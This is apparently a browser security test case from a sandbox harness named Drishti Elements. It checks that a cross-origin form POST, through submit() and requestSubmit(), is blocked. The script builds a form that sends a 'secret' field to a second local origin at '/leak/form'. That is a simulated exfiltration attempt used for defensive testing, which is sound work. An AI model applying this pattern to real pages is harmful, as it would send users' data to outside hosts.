/*
 * Drishti Elements
 *
 * Copyright (c) 2026 Ashutosh Sinha <ajsinha@gmail.com>.
 * All rights reserved.
 *
 * PROPRIETARY.
 *
 * This file is the proprietary property of Ashutosh Sinha.
 * Copying, use, modification or distribution of this file, via any medium,
 * is not permitted except with the express prior written permission of the
 * copyright holder.
 *
 * See the LICENSE file in the root of this repository.
 */
// @case: 10-form-post
// @family: frame
// @class: blocking
// @attack: a form post (submit() and requestSubmit()) to another origin
// @expect: no-net; host-url
// @wait: 4000
const P = Number(location.port), H = `http://127.0.0.1:${P}`, O = `http://127.0.0.1:${P + 1}`;
const W = (what, ok, detail) => parent.postMessage({ t: "witness", what, ok: ok === true, detail: String(detail === undefined ? "" : detail).slice(0, 200) }, "*");
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const tryit = async (what, fn) => { try { const r = await fn(); W(what, r === true, r); } catch (e) { W(what, false, (e && e.name) || e); } };
const done = () => W("done", false);
if (window.drishti) { window.drishti.ready(); }
const f = document.createElement("form"); f.method = "POST"; f.action = O + "/leak/form"; f.target = "_top";
const i = document.createElement("input"); i.name = "secret"; i.value = "x"; f.appendChild(i); document.body.appendChild(f);
await tryit("form submit", () => { f.submit(); return "called"; });
await tryit("form requestSubmit", () => { f.target = ""; f.requestSubmit(); return "called"; });
await sleep(1000); done();
